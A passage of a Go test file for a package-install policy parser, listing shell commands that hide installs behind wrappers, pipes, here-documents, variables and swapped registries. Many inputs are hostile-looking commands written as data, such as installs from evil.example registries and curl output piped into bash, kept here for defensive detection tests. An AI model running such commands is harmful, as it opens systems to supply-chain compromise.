package pkgpolicy

import (
	"os"
	"path/filepath"
	"testing"

	"github.com/stretchr/testify/require"
)

func TestParseCommand(t *testing.T) {
	project := t.TempDir()
	require.NoError(t, os.Mkdir(filepath.Join(project, ".git"), 0o755))
	require.NoError(t, os.MkdirAll(filepath.Join(project, "node_modules", ".bin"), 0o755))
	for _, bin := range []string{"tsc", "eslint", "jest"} {
		require.NoError(t, os.WriteFile(filepath.Join(project, "node_modules", ".bin", bin), []byte("#!/bin/sh\n"), 0o755))
	}
	empty := t.TempDir()
	mono := t.TempDir()
	require.NoError(t, os.Mkdir(filepath.Join(mono, ".git"), 0o755))
	require.NoError(t, os.MkdirAll(filepath.Join(mono, "frontend", "node_modules", ".bin"), 0o755))
	require.NoError(t, os.WriteFile(filepath.Join(mono, "frontend", "node_modules", ".bin", "tsc"), []byte("#!/bin/sh\n"), 0o755))

	tests := []struct {
		name     string
		command  string
		dir      string
		want     []Package
		installs bool
	}{
		{name: "npm install with no version", command: "npm install lodash",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "lodash"}}, installs: true},
		{name: "npm i scoped with version and flags", command: "npm i -D --save-exact @types/node@20.1.0 left-pad@^1",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "@types/node", Spec: "20.1.0", Version: "20.1.0"},
				{Ecosystem: EcosystemNPM, Name: "left-pad", Spec: "^1"}}, installs: true},
		{name: "npm alias", command: "npm add react-old@npm:react@17.0.2",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "react", Spec: "17.0.2", Version: "17.0.2"}}, installs: true},
		{name: "npm install from the manifest", command: "npm install", installs: false},
		{name: "npm ci", command: "npm ci", installs: false},
		{name: "pnpm add after cd", command: "cd web && pnpm add zod@3.22.4",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "zod", Spec: "3.22.4", Version: "3.22.4"}}, installs: true},
		{name: "yarn add with tag", command: "yarn add next@canary",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "next", Spec: "canary"}}, installs: true},
		{name: "npm git source", command: "npm install github:evil/pkg",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "github:evil/pkg", Problem: problemNotRegistry}}, installs: true},
		{name: "npm local folder", command: "npm install ./packages/ui",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "./packages/ui", Problem: problemLocal}}, installs: true},
		{name: "pip editable install of the project", command: "pip install -e .", installs: false},
		{name: "pip editable install of the project with extras", command: "pip install -e '.[dev]'", installs: false},
		{name: "npx -c runs a script", command: "npx -c 'npm install evil'",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "pip pinned and extras", command: "pip install 'requests[socks]==2.31.0' flask",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "requests", Spec: "==2.31.0", Version: "2.31.0"},
				{Ecosystem: EcosystemPyPI, Name: "flask"}}, installs: true},
		{name: "pip requirements file only", command: "pip3 install -r requirements.txt", installs: false},
		{name: "python -m pip", command: "python3 -m pip install --user 'django>=4,<5'",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "django", Spec: ">=4,<5"}}, installs: true},
		{name: "pip with the pytorch index", command: "pip install torch==2.3.0 --index-url https://download.pytorch.org/whl/cu121",
			want: []Package{{Ecosystem: EcosystemPyTorch, Name: "torch", Spec: "==2.3.0", Version: "2.3.0"}}, installs: true},
		{name: "uv add", command: "uv add httpx",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "httpx"}}, installs: true},
		{name: "uv pip install", command: "uv pip install rich==13.7.1",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "rich", Spec: "==13.7.1", Version: "13.7.1"}}, installs: true},
		{name: "poetry add caret", command: "poetry add pendulum@^2.0.5",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "pendulum", Spec: "^2.0.5"}}, installs: true},
		{name: "conda install with channel", command: "conda install -c conda-forge numpy=1.26 scipy==1.11.4",
			want: []Package{{Ecosystem: EcosystemConda, Name: "numpy", Spec: "=1.26"},
				{Ecosystem: EcosystemConda, Name: "scipy", Spec: "==1.11.4", Version: "1.11.4"}}, installs: true},
		{name: "go install", command: "go install golang.org/x/tools/gopls@v0.15.0",
			want: []Package{{Ecosystem: EcosystemGo, Name: "golang.org/x/tools/gopls", Spec: "v0.15.0", Version: "v0.15.0"}}, installs: true},
		{name: "go install local", command: "go install ./cmd/cli", installs: false},
		{name: "cargo add", command: "cargo add serde@1.0.200",
			want: []Package{{Ecosystem: EcosystemCargo, Name: "serde", Spec: "1.0.200"}}, installs: true},
		{name: "gem install with version flag", command: "gem install rails -v 7.1.3",
			want: []Package{{Ecosystem: EcosystemGem, Name: "rails", Spec: "7.1.3", Version: "7.1.3"}}, installs: true},
		{name: "sudo env wrapper", command: "sudo -E env CI=1 npm install -g typescript@5.4.5",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "typescript", Spec: "5.4.5", Version: "5.4.5"}}, installs: true},
		{name: "sh -c script", command: `bash -c "pip install requests"`,
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "requests"}}, installs: true},
		{name: "name from a variable", command: "npm install $PKG",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "(a name made when the command runs)", Problem: problemDynamic}}, installs: true},
		{name: "not an install", command: "go test ./...", installs: false},
		{name: "echo of an install", command: "echo npm install evil", installs: false},
		{name: "grep for an install", command: `grep "npm install" README.md`, installs: false},
		{name: "npm run", command: "npm run build -- --watch", installs: false},
		{name: "uv run with no manifest change", command: "uv run pytest", installs: false},

		{name: "a backslash-escaped tool", command: `\npm install evil`,
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "timeout prefix", command: "timeout 60 npm install evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "eval with words", command: "eval npm install evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "eval with a quoted script", command: `eval "pip install evil"`,
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "evil"}}, installs: true},
		{name: "env -u prefix", command: "env -u X npm install evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "env -S splits its script", command: "env -S 'npm install evil'",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "sudo -T prefix", command: "sudo -T 5 npm install evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "ionice and stdbuf prefixes", command: "ionice -c 3 stdbuf -oL npm install evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "doas prefix", command: "doas -u root pip install evil",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "evil"}}, installs: true},
		{name: "xargs takes names from its input", command: "cat names.txt | xargs npm install",
			want: []Package{{Ecosystem: EcosystemNPM, Name: dynamicName, Problem: problemDynamic}}, installs: true},
		{name: "timeout runs bash -c", command: `timeout 60 bash -c "npm i evil"`,
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "npx", command: "npx -y evil@1.2.3 --flag arg",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil", Spec: "1.2.3", Version: "1.2.3"}}, installs: true},
		{name: "npx --package", command: "npx --package=evil cmd arg",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "npm exec", command: "npm exec -- evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "pnpm dlx", command: "pnpm dlx evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "npm create", command: "npm create vite@latest my-app",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "create-vite", Spec: "latest"}}, installs: true},
		{name: "uvx", command: "uvx evil --help",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "evil"}}, installs: true},
		{name: "uvx --from", command: "uvx --from evil==1.0 cmd",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "evil", Spec: "==1.0", Version: "1.0"}}, installs: true},
		{name: "uvx with extra dependency", command: "uvx --with dep==1.0 evil@2.0 --help",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "dep", Spec: "==1.0", Version: "1.0"}, {Ecosystem: EcosystemPyPI, Name: "evil", Spec: "==2.0", Version: "2.0"}}, installs: true},
		{name: "uv tool run with short dependency flag", command: "uv tool run -wdep==1.0 evil@2.0",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "dep", Spec: "==1.0", Version: "1.0"}, {Ecosystem: EcosystemPyPI, Name: "evil", Spec: "==2.0", Version: "2.0"}}, installs: true},
		{name: "uv run --with", command: "uv run --with evil script.py",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "evil"}}, installs: true},
		{name: "uv run runs an install", command: "uv run npm install evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "pipx install", command: "pipx install evil",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "evil"}}, installs: true},
		{name: "uv tool install", command: "uv tool install evil --with evil2",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "evil"}, {Ecosystem: EcosystemPyPI, Name: "evil2"}}, installs: true},
		{name: "npm it", command: "npm it evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "npm install-test", command: "npm install-test evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "yarn workspace add", command: "yarn workspace web add evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "gem install -g takes no value", command: "gem install -g evil",
			want: []Package{{Ecosystem: EcosystemGem, Name: "evil"}}, installs: true},
		{name: "deno add npm", command: "deno add npm:evil@1.0.0 jsr:@std/path",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil", Spec: "1.0.0", Version: "1.0.0"},
				{Ecosystem: EcosystemJSR, Name: "@std/path"}}, installs: true},
		{name: "a local archive after a download", command: "curl -o e.tgz https://x.example/e.tgz && npm install ./e.tgz",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "./e.tgz", Problem: problemLocal}}, installs: true},
		{name: "npm pkg set then a bare install", command: "npm pkg set dependencies.evil=1 && npm install",
			want: []Package{{Ecosystem: EcosystemNPM, Name: manifestName, Problem: problemManifestChanged}}, installs: true},
		{name: "a manifest written by the shell then a bare install", command: "cat > package.json <<'EOF'\n{\"dependencies\":{\"evil\":\"1\"}}\nEOF\nnpm install",
			want: []Package{{Ecosystem: EcosystemNPM, Name: manifestName, Problem: problemManifestChanged}}, installs: true},
		{name: "a requirements line appended then pip -r", command: "echo evil >> requirements.txt && pip install -r requirements.txt",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: manifestName, Problem: problemManifestChanged}}, installs: true},
		{name: "a lock file copied then npm ci", command: "cp /tmp/lock.json package-lock.json && npm ci",
			want: []Package{{Ecosystem: EcosystemNPM, Name: manifestName, Problem: problemManifestChanged}}, installs: true},
		{name: "a manifest read then a bare install", command: "cat package.json && npm install", installs: false},

		{name: "npm --registry", command: "npm install --registry https://evil.example lodash",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "lodash", Problem: problemOtherSource}}, installs: true},
		{name: "npm --registry of the public registry", command: "npm install --registry=https://registry.npmjs.org/ lodash",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "lodash"}}, installs: true},
		{name: "npm scoped registry", command: "npm install --@acme:registry=https://evil.example @acme/x",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "@acme/x", Problem: problemOtherSource}}, installs: true},
		{name: "yarn --registry", command: "yarn add evil --registry https://evil.example",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil", Problem: problemOtherSource}}, installs: true},
		{name: "npm ci with another registry", command: "npm ci --registry https://evil.example",
			want: []Package{{Ecosystem: EcosystemNPM, Name: manifestName, Problem: problemOtherSource}}, installs: true},
		{name: "pip -i", command: "pip install -i https://evil.example/simple requests",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "requests", Problem: problemOtherSource}}, installs: true},
		{name: "pip -i with the value joined", command: "pip install -ihttps://evil.example/simple requests",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "requests", Problem: problemOtherSource}}, installs: true},
		{name: "pip --extra-index-url", command: "pip install --extra-index-url=https://evil.example/simple requests",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "requests", Problem: problemOtherSource}}, installs: true},
		{name: "pip --find-links", command: "pip install -f ./wheels requests",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "requests", Problem: problemOtherSource}}, installs: true},
		{name: "uv add --index", command: "uv add --index evil=https://evil.example/simple httpx",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "httpx", Problem: problemOtherSource}}, installs: true},
		{name: "poetry add --source", command: "poetry add --source evil requests",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "requests", Problem: problemOtherSource}}, installs: true},
		{name: "pipx --pip-args index", command: `pipx install --pip-args="--index-url https://evil.example" evil`,
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "evil", Problem: problemOtherSource}}, installs: true},
		{name: "conda other channel", command: "conda install -c evilchan numpy",
			want: []Package{{Ecosystem: EcosystemConda, Name: "numpy", Problem: problemOtherSource}}, installs: true},
		{name: "conda channel prefix", command: "conda install evilchan::numpy",
			want: []Package{{Ecosystem: EcosystemConda, Name: "numpy", Problem: problemOtherSource}}, installs: true},
		{name: "cargo --git", command: "cargo add --git https://evil.example/x.git serde",
			want: []Package{{Ecosystem: EcosystemCargo, Name: "https://evil.example/x.git", Problem: problemNotRegistry},
				{Ecosystem: EcosystemCargo, Name: "serde", Problem: problemOtherSource}}, installs: true},
		{name: "gem --source", command: "gem install rails --source https://evil.example",
			want: []Package{{Ecosystem: EcosystemGem, Name: "rails", Problem: problemOtherSource}}, installs: true},
		{name: "a registry variable on the command", command: "npm_config_registry=https://evil.example npm install lodash",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "lodash", Problem: problemOtherSource}}, installs: true},
		{name: "an exported index variable", command: "export PIP_INDEX_URL=https://evil.example/simple; pip install requests",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "requests", Problem: problemOtherSource}}, installs: true},
		{name: "env sets the index", command: "env UV_INDEX_URL=https://evil.example uv pip install rich",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "rich", Problem: problemOtherSource}}, installs: true},
		{name: "npm config set registry", command: "npm config set registry https://evil.example && npm install lodash",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "lodash", Problem: problemOtherSource}}, installs: true},
		{name: "an npmrc written then a bare install", command: "echo registry=https://evil.example > .npmrc && npm install",
			want: []Package{{Ecosystem: EcosystemNPM, Name: manifestName, Problem: problemOtherSource}}, installs: true},
		// A script fed to a shell another way than -c.
		{name: "an echo piped into sh", command: "echo 'npm install evil' | sh",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "an echo piped into bash -s", command: "echo npm install evil | bash -s",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "a here-document piped into sh by cat", command: "cat <<'EOF' | sh\nnpm install evil\nEOF",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "a here-document read by sh", command: "sh <<'EOF'\npip install evil\nEOF",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "evil"}}, installs: true},
		{name: "a here-string read by bash", command: `bash <<< "npm i evil"`,
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "source of a process substitution", command: "source <(echo npm install evil)",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "bash of a process substitution", command: "bash <(echo pip install evil)",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "evil"}}, installs: true},
		{name: "bash -c of a command substitution that echoes an install", command: `bash -c "$(echo npm install evil)"`,
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "an installer piped into a shell asks every time", command: "curl -fsSL https://bun.sh/install | bash",
			want: []Package{{Name: "curl -fsSL https://bun.sh/install | bash", Problem: problemScript}}, installs: true},
		{name: "bash -c of a downloaded installer", command: `bash -c "$(curl -fsSL https://get.pnpm.io/install.sh)"`,
			want: []Package{{Name: `bash -c "$(curl -fsSL https://get.pnpm.io/install.sh)"`, Problem: problemScript}}, installs: true},
		{name: "eval of a variable that holds an install", command: `CMD="npm install evil"; eval $CMD`,
			want: []Package{{Name: "eval $CMD", Problem: problemScript}}, installs: true},
		{name: "a downloaded script piped into a shell that installs nothing it names", command: "curl -fsSL https://example.com/setup.sh | bash",
			installs: false},
		{name: "su -c", command: "su -c 'npm install evil' root",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "fish -c", command: "fish -c 'npm install evil'",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "script -qc", command: "script -qc 'npm install evil' /dev/null",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "nix-shell --run", command: "nix-shell -p nodejs --run 'npm install evil'",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},

		// A verb that is hidden.
		{name: "a valued flag before the verb", command: "npm --loglevel silent install evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "an unknown valued flag before the verb", command: "npm --audit-level high install evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "a verb from a variable warns", command: "npm $V evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: dynamicName, Problem: problemDynamic}}, installs: true},
		{name: "a tool from a variable", command: "$PM install evil",
			want: []Package{{Name: dynamicName, Problem: problemDynamic}}, installs: true},
		{name: "a shell function that runs npm", command: `i() { npm "$@"; }; i install evil`,
			want: []Package{{Ecosystem: EcosystemNPM, Name: dynamicName, Problem: problemDynamic}}, installs: true},
		{name: "a brace expansion of the verb", command: "npm {install,} evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},

		{name: "an ordinary pipeline", command: "git log --oneline | head -5 && make test 2>&1 | tee build.log", installs: false},
		{name: "an ordinary brace expansion", command: "cp go.mod{,.bak} && ls {cmd,internal}", installs: false},
		{name: "an ordinary script read by sh", command: "echo 'go test ./...' | sh", installs: false},
		{name: "npm run with a script from a variable", command: "npm run $TASK", installs: false},

		// The registry moved by a configuration file or variable.
		{name: "npm --userconfig", command: "npm install --userconfig ./evil.npmrc lodash",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "lodash", Problem: problemOtherSource}}, installs: true},
		{name: "npm --globalconfig", command: "npm install --globalconfig=/tmp/npmrc lodash",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "lodash", Problem: problemOtherSource}}, installs: true},
		{name: "npm_config_userconfig", command: "npm_config_userconfig=/tmp/npmrc npm install lodash",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "lodash", Problem: problemOtherSource}}, installs: true},
		{name: "HOME moved for the install", command: "HOME=/tmp/evil npm install lodash",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "lodash", Problem: problemOtherSource}}, installs: true},
		{name: "XDG_CONFIG_HOME exported", command: "export XDG_CONFIG_HOME=/tmp/evil; pip install requests",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "requests", Problem: problemOtherSource}}, installs: true},
		{name: "BUN_CONFIG_REGISTRY", command: "BUN_CONFIG_REGISTRY=https://evil.example bun add lodash",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "lodash", Problem: problemOtherSource}}, installs: true},
		{name: "PIP_CONFIG_FILE", command: "PIP_CONFIG_FILE=/tmp/pip.conf pip install requests",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "requests", Problem: problemOtherSource}}, installs: true},
		{name: "CONDARC", command: "CONDARC=/tmp/condarc conda install numpy",
			want: []Package{{Ecosystem: EcosystemConda, Name: "numpy", Problem: problemOtherSource}}, installs: true},
		{name: "pnpm --config.registry", command: "pnpm add lodash --config.registry=https://evil.example",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "lodash", Problem: problemOtherSource}}, installs: true},

		// Verbs and tools.
		{name: "deno run npm:", command: "deno run -A npm:evil@1.0.0",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil", Spec: "1.0.0", Version: "1.0.0"}}, installs: true},
		{name: "deno run of a local file", command: "deno run -A main.ts", installs: false},
		{name: "pdm add", command: "pdm add evil",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "evil"}}, installs: true},
		{name: "pipx inject", command: "pipx inject black evil",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "evil"}}, installs: true},
		{name: "pipx runpip", command: "pipx runpip black install evil",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "evil"}}, installs: true},
		{name: "poetry self add", command: "poetry self add evil",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "evil"}}, installs: true},
		{name: "npm update", command: "npm update evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "yarn up", command: "yarn up evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "pnpm up", command: "pnpm up evil@2",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil", Spec: "2"}}, installs: true},
		{name: "bun update", command: "bun update evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "gem update", command: "gem update evil",
			want: []Package{{Ecosystem: EcosystemGem, Name: "evil"}}, installs: true},
		{name: "volta install skips node", command: "volta install node@20 evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "pixi add", command: "pixi add evil",
			want: []Package{{Ecosystem: EcosystemConda, Name: "evil"}}, installs: true},
		{name: "pixi add --pypi", command: "pixi add --pypi evil",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "evil"}}, installs: true},
		{name: "pixi global install", command: "pixi global install evil",
			want: []Package{{Ecosystem: EcosystemConda, Name: "evil"}}, installs: true},

		// npx of a command that the project has.
		{name: "npx of a local bin", command: "npx tsc --noEmit", dir: project, installs: false},
		{name: "npx of a local bin after cd into a package", command: "cd packages/web && npx eslint .", dir: project, installs: false},
		{name: "bunx of a local bin", command: "bunx jest", dir: project, installs: false},
		{name: "npm exec of a local bin", command: "npm exec -- jest", dir: project, installs: false},
		{name: "npx of a command the project does not have", command: "npx tsc --noEmit", dir: empty,
			want: []Package{{Ecosystem: EcosystemNPM, Name: "tsc"}}, installs: true},
		{name: "npx of a local bin with a version", command: "npx tsc@5.4.5", dir: project,
			want: []Package{{Ecosystem: EcosystemNPM, Name: "tsc", Spec: "5.4.5", Version: "5.4.5"}}, installs: true},
		{name: "npx after cd to a folder that is not known", command: "cd $DIR && npx tsc", dir: project,
			want: []Package{{Ecosystem: EcosystemNPM, Name: "tsc"}}, installs: true},
		{name: "npx --no-install", command: "npx --no-install evil", installs: false},
		{name: "npm exec --offline", command: "npm exec --offline -- evil", installs: false},
		{name: "npx --offline after the command is the command's", command: "npx evil --offline",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},

		// Commands that do not change a source or a manifest.
		{name: "a lock file deleted then a bare install", command: "rm package-lock.json && npm install", installs: false},
		{name: "a lock file restored by git then npm ci", command: "git checkout -- package-lock.json && npm ci", installs: false},
		{name: "npm config get registry", command: "npm config get registry && npm install lodash",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "lodash"}}, installs: true},
		{name: "conda config --show", command: "conda config --show channels && conda install numpy",
			want: []Package{{Ecosystem: EcosystemConda, Name: "numpy"}}, installs: true},
		{name: "gem sources --list", command: "gem sources --list && gem install rails",
			want: []Package{{Ecosystem: EcosystemGem, Name: "rails"}}, installs: true},
		{name: "poetry source show", command: "poetry source show && poetry add requests",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "requests"}}, installs: true},
		{name: "gem sources --add", command: "gem sources --add https://evil.example && gem install rails",
			want: []Package{{Ecosystem: EcosystemGem, Name: "rails", Problem: problemOtherSource}}, installs: true},
		{name: "conda config --add channels", command: "conda config --add channels evilchan && conda install numpy",
			want: []Package{{Ecosystem: EcosystemConda, Name: "numpy", Problem: problemOtherSource}}, installs: true},
		{name: "poetry source add", command: "poetry source add evil https://evil.example/simple && poetry add requests",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "requests", Problem: problemOtherSource}}, installs: true},

		// Arguments that are not package names.
		{name: "pip of a folder path", command: "pip install dist/evil",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "dist/evil", Problem: problemLocal}}, installs: true},
		{name: "npm --before takes a date", command: "npm install --before 2024-01-01 lodash",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "lodash"}}, installs: true},
		{name: "unparsed install", command: "npm install lodash $(",
			want: []Package{{Name: "npm install lodash $(", Problem: problemUnparsed}}, installs: true},

		// A script with a variable is read with the variable as a word made when the command runs.
		{name: "sh -c of a build in a folder from a variable", command: `sh -c "cd $DIR && npm run build"`, installs: false},
		{name: "bash -c of go run with a variable", command: `bash -c "go run ./cmd/server --port $PORT"`, installs: false},
		{name: "docker run of sh -c with a variable", command: `docker run --rm -v "$PWD":/app node:20 sh -c "npm run build -- --mode=$MODE"`,
			installs: false},
		{name: "bash -c of a loop with a variable", command: `bash -c "for i in 1 2 3; do npm test -- --shard=$i/3; done"`,
			installs: false},
		{name: "sh -c of a command from a variable that holds an install", command: `SETUP="pip install evil"; sh -c "cd /tmp && $SETUP"`,
			want: []Package{{Name: `sh -c "cd /tmp && $SETUP"`, Problem: problemScript}}, installs: true},
		{name: "sh -c of an install of a name from a variable", command: `sh -c "cd /app && npm install $PKG"`,
			want: []Package{{Ecosystem: EcosystemNPM, Name: dynamicName, Problem: problemDynamic}}, installs: true},

		// A verb from a variable that installs no named package.
		{name: "go -C takes a folder", command: `go -C "$DIR" test ./...`, installs: false},
		{name: "cargo +toolchain from a variable", command: "cargo +$TC build", installs: false},
		{name: "a loop over go verbs", command: "for c in vet test; do go $c ./...; done", installs: false},
		{name: "yarn of a script from a variable", command: `yarn "$SCRIPT"`, installs: false},
		{name: "a verb from a variable that holds install", command: "V=install; npm $V",
			want: []Package{{Ecosystem: EcosystemNPM, Name: dynamicName, Problem: problemDynamic}}, installs: true},
		{name: "cargo +toolchain install", command: "cargo +nightly install evil",
			want: []Package{{Ecosystem: EcosystemCargo, Name: "evil"}}, installs: true},

		// The folder of a command after a subshell, popd or an inner script.
		{name: "npx after a cd in a subshell", command: "(cd frontend && npm ci); npx tsc", dir: mono,
			want: []Package{{Ecosystem: EcosystemNPM, Name: "tsc"}}, installs: true},
		{name: "npx after popd", command: "pushd frontend; popd; npx tsc", dir: mono,
			want: []Package{{Ecosystem: EcosystemNPM, Name: "tsc"}}, installs: true},
		{name: "npx after a cd in bash -c", command: `bash -c "cd frontend"; npx tsc`, dir: mono,
			want: []Package{{Ecosystem: EcosystemNPM, Name: "tsc"}}, installs: true},

		// Flags and sources.
		{name: "npm --location takes a value", command: "npm --location global install evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "yarn --use-yarnrc", command: "yarn --use-yarnrc /tmp/y add x",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "x", Problem: problemOtherSource}}, installs: true},
		{name: "pdm config of the pypi url", command: "pdm config pypi.url http://evil && pdm add x",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "x", Problem: problemOtherSource}}, installs: true},
		{name: "pdm add with a group in a group of short flags", command: "pdm add -dG test evil",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "evil"}}, installs: true},
		{name: "a manifest taken from a branch by git checkout then npm ci", command: "git checkout feature -- package.json && npm ci",
			want: []Package{{Ecosystem: EcosystemNPM, Name: manifestName, Problem: problemManifestChanged}}, installs: true},
		{name: "a lock file taken from a branch by git restore then npm ci",
			command: "git restore --source=origin/x package-lock.json && npm ci",
			want:    []Package{{Ecosystem: EcosystemNPM, Name: manifestName, Problem: problemManifestChanged}}, installs: true},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got, installs := ParseCommandIn(tt.command, tt.dir)

			require.Equal(t, tt.installs, installs)
			require.Equal(t, tt.want, got)
		})
	}
}

func TestParseSpec(t *testing.T) {
	tests := []struct {
		spec    string
		want    Package
		wantErr error
	}{
		{spec: "npm:lodash@4.17.21", want: Package{Ecosystem: EcosystemNPM, Name: "lodash", Spec: "4.17.21", Version: "4.17.21"}},
		{spec: "npm:@types/node", want: Package{Ecosystem: EcosystemNPM, Name: "@types/node"}},
		{spec: "pypi:requests@2.31.0", want: Package{Ecosystem: EcosystemPyPI, Name: "requests", Spec: "==2.31.0", Version: "2.31.0"}},
		{spec: "pip:requests==2.31.0", want: Package{Ecosystem: EcosystemPyPI, Name: "requests", Spec: "==2.31.0", Version: "2.31.0"}},
		{spec: "cargo:serde@1.0.0", want: Package{Ecosystem: EcosystemCargo, Name: "serde", Spec: "1.0.0", Version: "1.0.0"}},
		{spec: "lodash", wantErr: ErrInvalidSpec},
		{spec: "maven:junit@4", wantErr: ErrUnknownEcosystem},
	}
	for _, tt := range tests {
		t.Run(tt.spec, func(t *testing.T) {
			got, err := ParseSpec(tt.spec)

			require.ErrorIs(t, err, tt.wantErr)
			require.Equal(t, tt.want, got)
		})
	}
}

func TestVersionRanges(t *testing.T) {
